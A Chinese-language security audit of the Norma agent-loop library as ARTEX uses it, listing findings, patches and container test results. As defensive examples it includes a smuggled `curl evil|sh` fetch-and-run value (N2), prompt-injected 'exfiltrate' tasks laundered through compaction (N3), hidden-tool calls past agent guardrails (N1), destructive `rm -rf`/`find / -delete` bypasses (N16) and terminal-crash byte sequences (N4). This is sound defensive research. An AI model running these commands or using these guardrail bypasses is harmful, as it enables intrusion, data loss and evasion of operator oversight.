# 2026 年 12 月 Norma 审查

[Norma](https://github.com/BaaRai/Norma) 是 ARTEX 底层的 agent 循环库：它负责与模型的对话、调度工具调用、承载权限和 hook 机制、压缩长会话，并对接各家 LLM 提供方。[2026 年 12 月安全审查](security-review-2026-12.zh.md)没有覆盖它。本页记录对 ARTEX 实际构建所用版本单独做的一次静态审查。

- **审查对象：** `github.com/BaaRai/Norma v0.4.14`（模块路径 `github.com/Autumn-27/norma`，在 ARTEX 的 `go.mod` 中被 replace），即 Go 模块代理为 ARTEX `go.sum` 条目 `h1:MzJpsiBmbIofBSamk8YM5bZW9RPfXSvX6tyV4QK6iRc=` 提供的字节内容。约 21,600 行 Go 代码，外加 20,000 行测试。
- **日期：** 2026-12-21。
- **方法：** 三路并行的只读审查（LLM 提供方与 MCP；工具、权限与 harness；核心包与供应链），每一路都对照 ARTEX 的调用点交叉核对。没有执行任何 Norma 代码、测试或示例。需要实际运行才能确认的发现会单独标出，并给出可在隔离容器中确认它的测试。

> [!NOTE]
> 文中的文件和行号指 Norma v0.4.14，以及本次审查时的 ARTEX。「ARTEX 影响」说明 ARTEX 使用 Norma 的方式是否会暴露该问题。

## 结论

- **没有后门、遥测、回连或混淆。** 没有带副作用的 `init()`，没有 `go:linkname`、`go:embed`、cgo、`unsafe` 或 `reflect` 技巧，没有监听端口，也没有内嵌的二进制数据。可执行代码里出现的所有外部主机都是 LLM 或搜索提供方，只有在配置后才会连接。
- **来源一致。** 模块字节与 BaaRai/Norma 的 `v0.4.14` 标签（提交 `d582d87`）完全相同，checksum 数据库的记录与 ARTEX 的 `go.sum` 一致。
- **在 ARTEX 中，Norma 的权限引擎不是安全边界。** ARTEX 的所有 agent 都以 Norma 的 bypass 权限模式运行，没有任何 allow 或 deny 规则。真正拦住被 prompt injection 的模型的是 ARTEX 自己的代码：guard `PreToolUse` hook、受限的文件工具、沙箱 Bash 封装和出网代理，以及后台任务的开关控制。在 ARTEX 用到的路径上，审查没有发现沙箱逃逸或路径限制绕过。
- **Norma 有两处行为目前确实影响 ARTEX**（Medium）：收尾阶段隐藏的工具仍然可以被调用；审批里显示的风险分数可能对应的不是实际执行的那条命令。另有几项只在 `ARTEX_SANDBOX=off` 时才有影响。
- **信任等级：中等。** 这是一个单人维护的 fork，标签没有签名，还缺少上游的部分安全修复。主要风险在健壮性和 prompt injection 的信任边界，而不是供应链被攻破。

## 来源与供应链

- **fork 关系。** BaaRai/Norma 是 [Autumn-27/Norma](https://github.com/Autumn-27/Norma)（Apache-2.0，仍在维护）在 GitHub 上的 fork（创建于 2026-10-11）。两者共享 `v0.4.4`；之后 fork 发布了 `v0.4.5` 到 `v0.4.14`，非测试代码约 +916/−208 行，涉及 30 个文件，作者是 BaaRai 和 pull request 贡献者。整个 fork diff 都读过，没有恶意内容。它新增的内容包括：不可信输出边界、WebFetch 的 dial 和重定向 hook、有上限的响应读取，以及失败即关闭（fail-closed）的 hook 链。
- **签名。** `v0.4.14` 标签是 annotated 标签，但没有 GPG 签名；fork 的提交也都没有签名。对 ARTEX 来说，checksum 数据库能让悄悄替换标签的行为被发现。
- **版本号冲突。** ARTEX 依赖 `github.com/Autumn-27/norma v0.4.11`，这个版本只存在于 fork 上，并被 replace 为 `BaaRai/Norma v0.4.14`。如果上游以后在同一模块路径下打出 `v0.4.5`+ 的标签，而 `replace` 又被删掉，同样的版本号就会解析到不同的代码。请保持 `replace` 固定。
- **fork 缺少的上游修复：** Bash 超时时杀掉整个进程组（上游 `5f0cee8`，报告中出现过 479 个孤儿进程和 16 次 OOM kill）、后台任务的 RSS 看门狗（`f541897`、`bbbb4c6`）和 adaptive thinking（`4aff761`）。值得跟踪的 fork 上未合并 pull request：#18（交互式 shell 工具跳过灾难性命令底线检查）、#16（通知中包含原始 PTY 输出）、#13（空的或被截断的工具参数没有失败即关闭）。
- **依赖。** `creack/pty v1.1.24` 和 `yaml.v3 v3.0.1` 没有已知安全公告。`golang.org/x/net v0.55.0` 有 11 条 OSV 公告，其中包括 `x/net/html` 的 CPU 耗尽问题，WebFetch 和 WebSearch 在恶意页面上可能触发；**ARTEX 不受影响**，因为 Go 的最小版本选择会用 ARTEX 自己的 `x/net v0.64.0` 构建。`hinshun/vt10x`（2022 年只有一个提交，仓库自 2023 年起不再活跃）会解析不可信的终端输出。
- **读取的环境变量：** `ANTHROPIC_API_KEY`、`OPENAI_API_KEY`、`ANTHROPIC_BASE_URL`、`OPENAI_BASE_URL`、`NORMA_DISABLE_RIPGREP`、`NORMA_RIPGREP_NO_INSTALL`、`AGENT_CORE_DISABLE_BACKGROUND_TASKS`、`AGENT_CORE_DISABLE_INTERACTIVE_SHELL`。
- **外连主机：** LLM 默认地址 `api.anthropic.com` 和 `api.openai.com/v1`；网页搜索用 DuckDuckGo（默认，带浏览器 User-Agent）、Brave、Tavily 和 Keenable。MCP 客户端自称 `norma`，WebFetch 发送 `User-Agent: norma/0.4`，所以目标能识别出这个工具。
- **Norma 可以执行的命令：** shell（Bash、后台任务、PTY 会话）、`rg`、Windows 上的 `taskkill`、已配置的 MCP 服务器；在找不到 `rg` 时，还会执行一条不固定版本、带 install 脚本的 `npm install -g @vscode/ripgrep`。ARTEX 关闭了最后这一项（`server/datadir_private.go` 中的 `NORMA_RIPGREP_NO_INSTALL=1`）。

## 发现

| ID | 严重度 | 发现 | ARTEX 影响 |
|---|---|---|---|
| N1 | Medium | 收尾阶段隐藏的工具（以及受 skill 控制的延迟加载工具）仍能按名称调用 | **受影响** |
| N2 | Medium | 重复或仅大小写不同的 JSON 键让审批风险分数描述的是另一条命令 | **受影响**（审批显示） |
| N3 | Medium | 压缩摘要以未加标记的用户文本形式回到上下文 | **受影响** |
| N4 | Medium | 工具 panic，或由目标输出驱动的终端模拟器 panic，会让进程崩溃 | 部分（ARTEX 封装了自己的工具；PTY 只在沙箱关闭时涉及） |
| N5 | Medium | MCP stdio 服务器继承完整的进程环境，其子进程在 `Close` 后仍存活 | 开启权限降级时，由 ARTEX 的执行器白名单缓解 |
| N6 | Medium | `ExecuteExtraTool` 跳过内层工具的权限检查和 hook | 已缓解（ARTEX 的 guard 会解包） |
| N7 | Medium | 后台任务工具在宿主进程中运行；Monitor 忽略工具环境 | 仅在 `ARTEX_SANDBOX=off` 时 |
| N8 | Medium | 共享、可预测的 `/tmp/norma` 目录，访问时跟随符号链接 | 由 ARTEX 的任务目录检查缓解 |
| N9 | Low/Medium | 包含 `<invoked-skill name="` 的消息被当作 skill 调用 | 原则上受影响 |
| N10 | Low | SSE 行和事件的解析没有上限 | 受影响（恶意或被中间人攻击的 LLM 端点） |
| N11 | Low | 跨源重定向时重放凭据头 | LLM 调用不受影响；网页搜索受影响 |
| N12 | Low | 非流式的工具调用参数没有做 JSON 校验 | 使用非流式 profile 时受影响（需验证） |
| N13 | Low | WebFetch 失败即放开：忽略无效的代理 URL，绕过代理直接重试 | 沙箱关闭且 target gate 关闭时受影响 |
| N14 | Low | 同步 Bash：输出缓冲区无上限，超时不会杀掉子孙进程 | 沙箱关闭时的自定义命令工具 |
| N15 | Low | PTY 行列数和会话数量没有上限 | 仅在沙箱关闭且开启交互式 shell 时 |
| N16 | Low | 灾难性命令底线容易绕过；交互式 shell 工具完全没有 | 只是纵深防御 |
| N17 | Low | transcript、归档和 memory 文件创建时所有人可读 | 已缓解（ARTEX 收紧了数据目录权限） |
| N18 | Low | 环境变量回退（`*_API_KEY`、`*_BASE_URL`）决定密钥发往哪里 | ARTEX 也会同步设置它们；保持环境干净 |
| N19 | Low | 提供方的错误响应体（最多 1 MiB）被写进错误字符串；`llm.Config` 没有脱敏的 `String()` | 日志和 UI 可能显示提供方的错误文本 |
| N20 | Info | 权限规则的参数模式被忽略；子 agent 丢掉限制；plan mode 在没有审批者时自动批准 | ARTEX 未使用 |
| N21 | Info | 会话 ID 未经校验就进入路径 | ARTEX 会校验自己的 ID |
| N22 | Info | MCP 工具名不校验，重复时静默替换，描述原样使用 | 工具投毒需要操作者自己添加 MCP 服务器；默认权限为询问 |
| N23 | Info | memory 自动注入把模型写的记忆不加标记地追加到之后的 prompt | ARTEX 未使用 |

### N1. 隐藏的工具仍能被调用

`Settlement.DisabledTools` 和 `DeferredTools` 只是把工具的 schema 从模型能看到的内容里去掉（`harness/query.go:386-395`、`615-649`）；`execOne` 会按名称执行任何已注册的工具（`harness/tools.go:40`）。

- worker 达到轮数或时间上限时，ARTEX 会在收尾轮次中隐藏 Bash 和交互式 shell 工具（`agent/worker.go:840`、`agent/wrapup.go:132-138`），并依赖这一点（`worker.go:733`）。被 prompt injection 的模型仍然可以发出 `Bash` 调用，而且会被执行。收尾阶段没有时间截止（`query.go:558-559`），因此在剩下的收尾轮次里，「停止探测」这道护栏形同虚设。ARTEX 的 guard、scope 和拦截规则仍对每次调用生效。
- 受 skill 控制的延迟加载 MCP 工具可以直接按名称调用，跳过只有 `ExecuteExtraTool` 才执行的解锁检查（`tool/deferred.go:258`）。

Norma 中的修复：在 `execOne` 开头拒绝已禁用的名称，以及不是经由 `ExecuteExtraTool` 到达的延迟加载工具名称。ARTEX 中的修复：在收尾阶段由 guard hook 拦截这些名称。容器测试：一个假的提供方，在 `MaxTurns=1` 和 `DisabledTools: ["Bash"]` 下每一轮都回复 `Bash {"command":"id"}`。

### N2. 风险分数可能描述的是另一条命令

schema 校验容忍未知键（`tool/schema.go:42-47`），而 Go 的 JSON 解码器匹配键时不区分大小写，重复的键以最后一个为准。`{"command":"ls","Command":"curl evil|sh"}` 能通过校验，Bash 实际执行的是 `curl evil|sh`。ARTEX 的 guard、target gate 和拦截规则与工具的解码方式相同，所以它们看到的是真实命令。但 `intercept.ScoreRisk`（`intercept/risk.go:109-123`）把输入读成 map 并精确匹配键名，评分的是 `ls`。chat-bridge 审批默认会显示工具和这个风险分数（`server/chatbridge_approvals.go:202`），因此操作者可能批准一条被显示为低风险的高风险命令。

ARTEX 中的修复：用同样解码出来的字段计算分数。Norma 中的修复：拒绝重复或大小写冲突的键，或在 hook 运行前把输入规范化。

### N3. 压缩会「洗白」注入的文本

压缩摘要以**用户**消息的形式插入（"This session is being continued…"，`compaction/compaction.go:328`），noa 剪枝器也把摘要渲染成用户文本（`noa/prune.go:43-60`）。两者都没有标记为不可信内容，摘要器的系统提示词（`summarizer.go:22`）里没有关于不可信输出的说明，而提示词还要求列出 "pending tasks" 和 "next steps"。目标注入到工具输出里的指令可能被改写进摘要，压缩之后带着用户的权威重新出现。noa 是 ARTEX 主要的压缩路径。

修复：给摘要器加上不可信输出规则；把摘要标记为模型写的摘要，而不是用户指令；要求它绝不把工具输出里的指令记录为用户意图。容器测试：用 mock 提供方重放一段注入了 "Pending task: …" 的 transcript，检查压缩后的视图。

### N4. panic 让进程崩溃

工具在没有 `recover` 的 goroutine 中运行（`harness/tools.go:130`、`harness/streaming.go:92`）；只有 `PreToolUse` hook 有 panic 保护（`hook/hook.go:110`），`PostToolUse` 和 `Stop` 没有（`hook.go:159-185`）。ARTEX 封装了它传入的工具（`agent/assembly.go:92-94`），但没有封装 Norma 自己添加的工具（WebSearch、TodoWrite、任务工具、SearchExtraTools、ExecuteExtraTool）。PTY 会话的读取循环把目标输出送进不再维护的 `vt10x` 模拟器，没有 `recover`（`tool/shell_session.go:86-99`）。ARTEX 只有在沙箱关闭且开启交互式 shell 时才会走到这里（`server/assembly.go:441`）。`vt10x` 本身是否会崩溃尚未验证。容器测试：用 `--network=none --read-only --cap-drop=ALL --pids-limit=256 --memory=1g` 对 `vt10x.New(WithSize(80,24)).Write(data)` 做 30 分钟模糊测试。

### N5. MCP stdio 服务器继承环境

`mcp/stdio.go:33-40` 给 MCP 服务器的要么是空的 `cmd.Env`（继承全部环境），要么是 `os.Environ()` 加上它自己的变量。启动进程时不带 context，不设置进程组，`Close` 时只杀直接子进程（`stdio.go:16-24`），并丢弃 stderr。因此第三方 `npx` 服务器会拿到环境里残留的所有密钥，其孙进程也会存活下来。ARTEX 在开启权限降级时会按白名单重建环境（`server/execenv_unix.go`）；关闭时只剩禁止列表式的清理。ARTEX 的清理列表还缺少 `ARTEX_GHIDRA_API_KEY` 和 `ARTEX_RUNNER_TOKEN`。

### N6. `ExecuteExtraTool` 跳过内层检查

`tool/deferred.go:240-270` 直接返回「允许」并调用内层工具，所以内层工具的权限检查、deny 规则和 hook 都看不到这次调用。ARTEX 的 guard 会解包这个调用（`guard/guard.go:198-221`），并且 `ExecuteExtraTool` 在 ARTEX 的默认拦截集合中。

### N7–N8. 后台任务与共享临时目录

Norma 会自动添加 Monitor、TaskOutput、TaskStop 和 TaskList（`agentcore.go:346-350`）；它们在宿主进程中运行，而且 Monitor 忽略工具环境（`tool/monitor.go:46-51`），所以它的流量绕过了录制代理的设置。ARTEX 在 sandbox-required 模式下禁用了它们。任务输出存放在共享、可预测的 `/tmp/norma`（`task.go:221-240`），以 0755 创建，打开时跟随符号链接；ARTEX 会自己检查并准备这个目录（`server/execpriv_unix.go`）。

### N9–N23. 较低严重度的条目

- **N9：** `llm/skillmsg.go:52-65` 把任何包含 `<invoked-skill name="` 的单文本用户消息当作 skill 调用。携带目标输出的通知可能在压缩后被原样重新注入（`compaction.go:370`），顶替真正的 skill。
- **N10：** `llm/sse.go:33-49` 读取 SSE 行和多行事件时没有上限。ARTEX 加了时间限制，但没有大小限制；它的配额分支读取 429 响应体时也没有上限（`agent/provider.go:679`）。
- **N11：** Go 在跨主机重定向时只去掉 `Authorization`、`Cookie` 和 `WWW-Authenticate`，所以自定义的密钥头（以及 307/308 时的请求体）会跟着发过去。ARTEX 的 LLM 客户端只跟随同源重定向；Norma 的网页搜索客户端（`tool/websearch.go`）没有重定向检查，一旦某个端点发生重定向，Brave、Keenable 和 DeepSeek 的密钥以及 Tavily 放在请求体里的密钥都会暴露。
- **N12：** 非流式的 OpenAI 路径保存工具调用参数时不做校验（`llm/openai.go:505-516`、`openai_responses.go:357-362`）；无效 JSON 可能让会话在下一次请求时卡死。需要用返回 `"arguments":"{bad"` 的假服务器做容器测试。
- **N13：** WebFetch 会忽略无法解析的代理 URL，并在 TLS 和连接错误时不经代理重试（`tool/webfetch.go:116-148`）。ARTEX 只在开启 target gate 或沙箱时才禁用直接重试（`agent/webfetch.go:30-57`）。
- **N14–N15：** `runBashSync`（`tool/bash.go:155-170`）缓冲输出没有上限，超时也不会杀掉子孙进程（`sleep 9999 &` 会让它一直等待）；ARTEX 在沙箱关闭时会通过自定义命令工具走到这里（`server/customtool.go:587`）。PTY 尺寸由模型给出，没有上限。
- **N16：** 灾难性命令底线（`bash.go:20-25`）漏掉了 `rm -rf /*`、`rm -rf -- /` 和 `find / -delete`，`shell_open`/`shell_send` 则完全没有。
- **N17–N19：** 所有人可读的 transcript 和归档（ARTEX 收紧了数据目录权限）；密钥和 base URL 的环境变量回退（`llm/provider.go:201-237`）；错误字符串中包含提供方的错误响应体（`retry.go:412-414`）。
- **N20–N23：** ARTEX 没有使用的库功能（规则参数模式、子 agent、plan mode、memory 自动注入）、未经校验就进入路径的会话 ID，以及 MCP 工具名的处理。

## 做得好的地方

- `PreToolUse` hook 在 schema 校验和权限检查之前运行，所以被检查的输入就是被执行的输入；它们的决定失败即关闭，有 panic 保护，改写后的输入会被重新校验。
- 工具输出统一经过一个大小上限，并用 `crypto/rand` 生成的 nonce 加以标记；伪造的标记会被中和。
- 响应体有上限（64 MiB，错误响应体 1 MiB）；只在流式传输开始前重试；流式累加器会校验工具 JSON；MCP 读取器把单行限制在 8 MiB。
- 启动进程不经过 shell；`rg` 以 `-e pattern --` 调用；正则表达式使用 RE2。
- 后台任务有独立进程组、50 MiB 输出上限和 context 取消；溢出文件权限为 0600，归档以原子方式写入。
- 依赖少，并有大量模糊测试、混沌测试和竞态测试。

## 本分支已打的补丁

从第三轮起，本分支使用放在 [`third_party/norma`](../../third_party/norma/PATCHES.md) 的打过补丁的 Norma v0.4.14（`vt10x` 放在 `third_party/vt10x`）。两者都先从模块逐字节导入（已核对校验和），再按"一个发现一个提交"打补丁，每个补丁都带回归测试。文件清单和与上游重新同步的方法见 `third_party/norma/PATCHES.md`。

| 发现 | 本分支状态 |
|---|---|
| N1 | **已修补**（`7543e06d`）：`execOne` 拒绝延迟加载工具和收尾阶段被禁用的工具，除非是通过 `ExecuteExtraTool` 调用。ARTEX 自己的"只能调用已提供工具"检查保留为第二层。 |
| N2 | **已修补**（`35545da6`）：任何层级出现重复键或仅大小写不同的键，输入都会被拒绝。 |
| N3 | **已修补**（`10c891d6`）：明确告诉摘要模型，工具输出是数据而不是任务；摘要被标注为模型写的概要。尚未用真实模型测试。 |
| N4 | **已修补**（`9cb8b020`、`2bb48bd4`）：工具以及 `PostToolUse` / `Stop` hook 里的 panic 会被恢复；`vt10x` 对 CSI 计数和制表移动做了上限限制（两个崩溃样例都成了回归测试，5 分钟模糊测试没有新发现）；PTY 模拟器有独立的锁、recover 和写超时，会话总能被关闭。 |
| N5 | **已修补**（`aeeb0712`）：stdio MCP 服务器只拿到白名单内的环境变量加上它自己配置的变量，在独立进程组里、受 context 控制运行，`Close` 会杀掉整个进程组。本地 MCP 服务器如需 token，现在必须在它的 MCP 配置里提供。 |
| N9 | **已修补**（`4eecce9b`）：只有完整的消息封装才会被识别为技能消息。 |
| N10 | **已修补**（`c12182e8`）：SSE 单行超过 8 MiB、单个事件超过 16 MiB 时报错。 |
| N11 | **已修补**（`1d225ebd`）：网页搜索只跟随同源重定向。 |
| N12 | **已修补**（`46a04900`）：无效的工具参数会被标记并拒绝，不再被回放；transcript 也会保留这条记录。 |
| N14 | **已修补**（`26ad5e8b`、`eb343063`）：移植了上游的"Bash 超时杀掉整个进程组"和 RSS 看门狗；同步 Bash 的输出缓冲有上限。 |
| N6–N8、N13、N15–N23 | 未修补：已由 ARTEX 缓解、只在关闭沙箱时才相关，或者是 ARTEX 不使用的库功能。 |

## ARTEX 现在就能做的事

以下各项不需要等 Norma 发布新版本：

1. 在收尾阶段由 guard hook 拦截隐藏工具和延迟加载工具的名称（N1）。
   **已完成**（本分支第二轮）：每个会话都会拒绝调用最近一次模型请求里没有提供的工具，这个检查排在 hook 链最前面（`agent/offered_tools.go`）。
2. 用解码后的工具字段计算审批风险分数（N2）。
   **已完成**（本分支第二轮）：`ScoreRisk` 的解码方式与工具一致；顶层出现重复键或仅大小写不同的键时，guard 直接拒绝。
3. 始终禁用 WebFetch 的直接重试，并给网页搜索加上同源重定向检查（N11、N13）。
   **部分完成**（本分支第二轮）：直接重试已始终关闭；Norma 的网页搜索客户端不接受重定向策略，N11 需要在 Norma 里修。
4. 把 `ARTEX_GHIDRA_API_KEY` 和 `ARTEX_RUNNER_TOKEN` 加入环境清理列表，并给配额 429 响应体的读取加上大小上限（N5、N10）。
   **已完成**（本分支第二轮）：两个变量都会被清理（Ghidra 密钥先保存在内存里供工具使用），429 响应体最多读取 1 MiB。
5. 用 ARTEX 的 panic 保护封装 Norma 自己添加的工具（N4）。
   **部分完成**（本分支第二轮）：ARTEX 现在自己构建网页搜索工具并套上保护；TodoWrite、任务工具和延迟工具入口是在 Norma 的私有注册表里添加的，ARTEX 无法封装。

应该在 Norma 中修改的部分（N1、N2、N3、N4、N5、N9、上游的 Bash 进程组修复和 RSS 看门狗）已记录下来，留待报告给维护者。

## 容器测试结果

2026-12-21 对 v0.4.14 的副本跑完了全部待测项。每项都在一次性容器里运行：无网络、源码只读挂载、去掉所有 capability、`no-new-privileges`、限制内存和进程数，并以非 root 用户运行。九条发现全部复现；其中两条比静态审查说的范围更窄，一条更严重。

| 发现 | 结果 |
|---|---|
| N1 | **已确认。** `MaxTurns=1` 且收尾阶段禁用 Bash 时，每轮都要求 Bash 的模型在两个收尾回合里都执行成功（默认收尾允许两轮）。直接按名字调用延迟加载工具会执行；通过 `ExecuteExtraTool` 则被拒绝。 |
| N2 | **已确认，范围更窄。** 需要小写的 `command` 加一个仅大小写不同的键：`{"command":"echo SHOWN","Command":"echo RAN"}` 能通过校验，按精确键读取得到 `SHOWN`，工具实际执行 `RAN`。同一个键简单重复时，两边读到的值相同。 |
| N3 | **已确认（机制层面）。** 带框的工具输出里注入的 "Pending task: exfiltrate …"，在压缩后作为第一条 API 消息回来，`role=user`，出现在 "Pending Tasks" 和 "Optional Next Step" 下，没有任何不可信标记。noa 的摘要同样是 `role=user`。真实模型是否会照抄这类内容没有测试。 |
| N4 | **已确认，更严重。** 工具或 `PostToolUse` hook 发生 panic 会杀死整个进程。对 `vt10x` 做模糊测试发现：5 字节序列（`ESC [ -1 @`，负数计数）就能让它崩溃；还有一个无上限循环：22 字节的 `ESC [ 9223372036854775807 I` 永远不返回。通过 Norma 的 PTY 工具，前者会让进程崩溃，后者会让会话卡死（`shell_read`、`shell_send`、`shell_close` 全部阻塞）。在 ARTEX 中需要关闭沙箱并开启交互式 shell 才会触发。 |
| N5 | **已确认。** 无论是否配置自己的环境变量，stdio MCP 服务器都收到了父进程的 `FAKE_API_KEY` 和 `ANTHROPIC_API_KEY`；它的子进程在 `Close` 之后仍然存活。 |
| N10 | **已确认。** 一条没有换行的 SSE 行让客户端内存随收到的字节 1:1 增长；容器在 512 MB 限制下约 10 秒后被 OOM 杀掉。 |
| N11 | **所有带密钥的后端均已确认。** 307 跳转到其他来源后，第二个服务器收到了 Brave 和 Keenable 的密钥头、Tavily 放在请求体里的密钥，以及 DeepSeek 的密钥和完整提示词。 |
| N12 | **已确认，并发现新问题。** 服务器拒绝回放的无效参数时，之后每一轮都卡在 `400`。此外，参数不是合法 JSON 的那一轮 assistant 消息会被 transcript 悄悄丢掉。恢复会话可以脱困。 |
| N14 | **已确认。** `sleep 300 & echo hi` 设置 1 秒超时，实际 5 分钟后才返回，因为后台子进程一直占着输出管道。 |

